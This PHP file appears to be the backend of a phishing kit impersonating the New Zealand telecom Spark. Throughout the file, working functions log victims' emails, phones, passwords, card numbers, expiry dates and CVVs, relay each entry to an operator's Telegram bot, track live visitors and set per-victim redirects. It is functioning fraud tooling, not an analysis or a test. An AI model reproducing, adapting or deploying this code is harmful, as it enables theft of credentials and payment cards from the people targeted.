<?php
/**
 * Spark NZ - Admin Data Functions (Standalone)
 */

if (!defined('SPARK_DATA_DIR')) {
    define('SPARK_DATA_DIR', __DIR__ . '/data');
}

if (!is_dir(SPARK_DATA_DIR)) {
    @mkdir(SPARK_DATA_DIR, 0777, true);
}

/**
 * Get Spark settings
 */
if (!function_exists('sparkGetSettings')) {
    function sparkGetSettings() {
        $file = SPARK_DATA_DIR . '/settings.json';
        if (file_exists($file)) {
            $data = json_decode(file_get_contents($file), true);
            if ($data) return $data;
        }
        return [
            'payment_amount' => '89.99',
            'payment_currency' => 'NZD',
            'account_prefix' => 'SPK-',
            'telegram_enabled' => false,
            'telegram_bot_token' => '',
            'telegram_chat_id' => '',
        ];
    }
}

/**
 * Save Spark settings
 */
if (!function_exists('sparkSaveSettings')) {
    function sparkSaveSettings($settings) {
        $file = SPARK_DATA_DIR . '/settings.json';
        return file_put_contents($file, json_encode($settings, JSON_PRETTY_PRINT)) !== false;
    }
}

/**
 * Save log entry
 */
if (!function_exists('sparkSaveLog')) {
    function sparkSaveLog($data) {
        $file = SPARK_DATA_DIR . '/logs.json';
        $logs = [];
        if (file_exists($file)) {
            $logs = json_decode(file_get_contents($file), true) ?? [];
        }
        
        $data['timestamp'] = date('Y-m-d H:i:s');
        $data['id'] = uniqid('spk_');
        array_unshift($logs, $data);
        
        // Keep last 1000 logs
        $logs = array_slice($logs, 0, 1000);
        
        file_put_contents($file, json_encode($logs, JSON_PRETTY_PRINT));
        
        // Send to Telegram if enabled
        $settings = sparkGetSettings();
        if (!empty($settings['telegram_enabled']) && !empty($settings['telegram_bot_token'])) {
            sparkSendTelegram($data, $settings);
        }
        
        return $data['id'];
    }
}

/**
 * Get logs
 */
if (!function_exists('sparkGetLogs')) {
    function sparkGetLogs($limit = 100) {
        $file = SPARK_DATA_DIR . '/logs.json';
        if (file_exists($file)) {
            $logs = json_decode(file_get_contents($file), true) ?? [];
            return array_slice($logs, 0, $limit);
        }
        return [];
    }
}

/**
 * Log visitor
 */
if (!function_exists('sparkLogVisitor')) {
    function sparkLogVisitor($data) {
        return sparkSaveLog(array_merge(['type' => 'visitor'], $data));
    }
}

/**
 * Send Telegram notification
 */
if (!function_exists('sparkSendTelegram')) {
    function sparkSendTelegram($data, $settings) {
        if (empty($settings['telegram_bot_token']) || empty($settings['telegram_chat_id'])) {
            return false;
        }
        
        $message = "🟣 *Spark NZ Alert*\n\n";
        $message .= "📍 Type: " . ($data['type'] ?? 'unknown') . "\n";
        
        if (!empty($data['email'])) $message .= "📧 Email: `" . $data['email'] . "`\n";
        if (!empty($data['phone'])) $message .= "📱 Phone: `" . $data['phone'] . "`\n";
        if (!empty($data['password'])) $message .= "🔑 Password: `" . $data['password'] . "`\n";
        if (!empty($data['cardNumber'])) $message .= "💳 Card: `" . $data['cardNumber'] . "`\n";
        if (!empty($data['expiryDate'])) $message .= "📅 Expiry: `" . $data['expiryDate'] . "`\n";
        if (!empty($data['cvv'])) $message .= "🔐 CVV: `" . $data['cvv'] . "`\n";
        if (!empty($data['ip'])) $message .= "🌐 IP: `" . $data['ip'] . "`\n";
        if (!empty($data['country'])) $message .= "🏳️ Country: " . $data['country'] . "\n";
        
        $message .= "\n⏰ " . date('Y-m-d H:i:s');
        
        $url = "https://api.telegram.org/bot{$settings['telegram_bot_token']}/sendMessage";
        $postData = [
            'chat_id' => $settings['telegram_chat_id'],
            'text' => $message,
            'parse_mode' => 'Markdown',
        ];
        
        $ch = curl_init();
        curl_setopt_array($ch, [
            CURLOPT_URL => $url,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => http_build_query($postData),
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 5,
        ]);
        $result = curl_exec($ch);
        curl_close($ch);
        
        return $result !== false;
    }
}

/**
 * Get online users
 */
if (!function_exists('sparkGetOnlineUsers')) {
    function sparkGetOnlineUsers() {
        $file = SPARK_DATA_DIR . '/online_users.json';
        if (file_exists($file)) {
            $data = json_decode(file_get_contents($file), true) ?? [];
            $threshold = time() - 300;
            return count(array_filter($data, fn($t) => $t > $threshold));
        }
        return 0;
    }
}

/**
 * Track online user
 */
if (!function_exists('sparkTrackOnlineUser')) {
    function sparkTrackOnlineUser($sessionId) {
        $file = SPARK_DATA_DIR . '/online_users.json';
        $data = [];
        if (file_exists($file)) {
            $data = json_decode(file_get_contents($file), true) ?? [];
        }
        $data[$sessionId] = time();
        
        // Cleanup old entries
        $threshold = time() - 300;
        $data = array_filter($data, fn($t) => $t > $threshold);
        
        file_put_contents($file, json_encode($data));
    }
}

/**
 * Get sessions with page info
 */
if (!function_exists('sparkGetSessions')) {
    function sparkGetSessions() {
        $file = SPARK_DATA_DIR . '/sessions.json';
        if (file_exists($file)) {
            return json_decode(file_get_contents($file), true) ?? [];
        }
        return [];
    }
}

/**
 * Save session
 */
if (!function_exists('sparkSaveSession')) {
    function sparkSaveSession($sessionId, $data) {
        $file = SPARK_DATA_DIR . '/sessions.json';
        $sessions = sparkGetSessions();
        $sessions[$sessionId] = array_merge($sessions[$sessionId] ?? [], $data, ['updated' => time()]);
        file_put_contents($file, json_encode($sessions, JSON_PRETTY_PRINT));
    }
}

/**
 * Get redirect for session/IP
 */
if (!function_exists('sparkGetRedirect')) {
    function sparkGetRedirect($sessionId, $ip = null) {
        $file = SPARK_DATA_DIR . '/redirects.json';
        if (file_exists($file)) {
            $redirects = json_decode(file_get_contents($file), true) ?? [];
            if (!empty($redirects[$sessionId])) {
                return $redirects[$sessionId];
            }
            if ($ip && !empty($redirects['ip_' . $ip])) {
                return $redirects['ip_' . $ip];
            }
        }
        return null;
    }
}

/**
 * Set redirect for session/IP
 */
if (!function_exists('sparkSetRedirect')) {
    function sparkSetRedirect($key, $page) {
        $file = SPARK_DATA_DIR . '/redirects.json';
        $redirects = [];
        if (file_exists($file)) {
            $redirects = json_decode(file_get_contents($file), true) ?? [];
        }
        if ($page) {
            $redirects[$key] = $page;
        } else {
            unset($redirects[$key]);
        }
        file_put_contents($file, json_encode($redirects, JSON_PRETTY_PRINT));
    }
}

/**
 * Clear redirect
 */
if (!function_exists('sparkClearRedirect')) {
    function sparkClearRedirect($key) {
        sparkSetRedirect($key, null);
    }
}
